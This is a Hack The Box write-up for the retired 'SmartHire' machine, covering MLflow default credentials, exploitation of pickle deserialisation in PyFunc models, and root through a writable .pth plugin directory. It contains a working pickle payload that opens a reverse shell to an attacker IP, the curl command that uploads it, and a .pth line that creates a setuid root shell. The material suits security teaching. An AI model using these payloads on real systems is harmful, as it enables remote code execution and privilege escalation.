# SmartHire — HackTheBox Writeup

**Platform:** Hack The Box · **OS:** Linux · **Difficulty:** Medium · Retired 26 Sep 2026

> Written from public sources after the machine retired — I did not record my own run of this box. Credit to [0xdf's SmartHire walkthrough](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html) for the research this write-up is based on. Flags are left out, per Hack The Box's rules. Replace example IPs and the listener address with your own.

---

## Summary

SmartHire is an AI-powered HR site that trains models to score résumés. A subdomain runs **MLflow** behind HTTP basic auth, reachable with example creds from the MLflow docs. MLflow's PyFunc models are deserialised unsafely (one of the HiddenLayer CVE-2024-3705x family), so overwriting the pickled model over the artifacts API runs my code the next time the site scores a résumé — a shell as `svcweb`. For root, a `sudo`-runnable script adds a group-writable plugins directory to Python's path with `site.addsitedir`; a malicious `.pth` path-configuration file in that directory runs as code when the script starts.

| Stage | Technique |
|---|---|
| Access | MLflow basic auth with doc default creds (`admin`/`password`) |
| Foothold | PyFunc pickle deserialisation (CVE-2024-37054) → shell as `svcweb` |
| Root | `sudo` script `site.addsitedir` on a writable dir → malicious `.pth` |

---

## Recon

```bash
nmap -p- --min-rate 10000 10.129.x.x
```

SSH (22) and HTTP (80) redirecting to `smarthire.htb` (Flask). Subdomain fuzzing finds `models.smarthire.htb`, which returns `WWW-Authenticate: Basic realm="mlflow"`.

## Access — MLflow default creds

The 401 points at the MLflow auth docs, whose examples use `admin`/`password`. Those work on the MLflow instance (version 2.14.1).

## Foothold — PyFunc pickle deserialisation

MLflow ≤ this version deserialises models unsafely (CVE-2024-37052…37060). The run here is a PyFunc model, so `python_model.pkl` is the pickle that gets loaded. With the tracking server proxying artifacts, both read and write go through `/api/2.0/mlflow-artifacts/artifacts/<path>`. Confirm write access, then overwrite the pickle with a `__reduce__` payload:

```python
import os, pickle
class P:
    def __reduce__(self):
        return os.system, ("bash -c 'bash -i >& /dev/tcp/10.10.x.x/443 0>&1'",)
open("payload.pkl","wb").write(pickle.dumps(P()))
```

```bash
curl -X PUT --data-binary @payload.pkl \
  'http://admin:password@models.smarthire.htb/api/2.0/mlflow-artifacts/artifacts/0/<run-id>/artifacts/model/python_model.pkl'
```

Use `--data-binary` (not `-d`, which strips newlines and corrupts the pickle). The model is only loaded on **scoring**, so upload a résumé CSV to be scored on the main site — not training data, which would rebuild the model and overwrite the payload. That lands a shell as `svcweb`; `user.txt` is in their home.

## Root — writable plugin dir on the Python path

`svcweb` can run a script as root:

```
(root) NOPASSWD: /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py *
```

`mlflowctl.py` loads plugins by walking `plugins/` and calling `site.addsitedir()` on each subdirectory:

```python
for path in PLUGINS_DIR.iterdir():
    if path.is_dir():
        site.addsitedir(str(path))
```

`plugins/dev` is empty but writable by the `devs` group, which `svcweb` is in. `site.addsitedir` doesn't just add the directory to `sys.path` — it also reads any `.pth` file there, and a line in a `.pth` file that starts with `import` is **executed**. Drop a malicious `.pth`:

```bash
echo 'import os; os.system("install -m4755 /bin/bash /tmp/rootbash")' \
  > /opt/tools/mlflow_ctl/plugins/dev/x.pth
sudo /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py status
/tmp/rootbash -p   # euid root
```

Read `root.txt`.

## How to fix it

- Upgrade MLflow and never deserialise untrusted models; don't expose the tracking/artifacts API to users who shouldn't push models, and change the documented default credentials.
- Don't `sudo`-run a script that adds a group-writable directory to the Python path; `site.addsitedir` treats `.pth` files as code. Keep plugin directories root-owned.
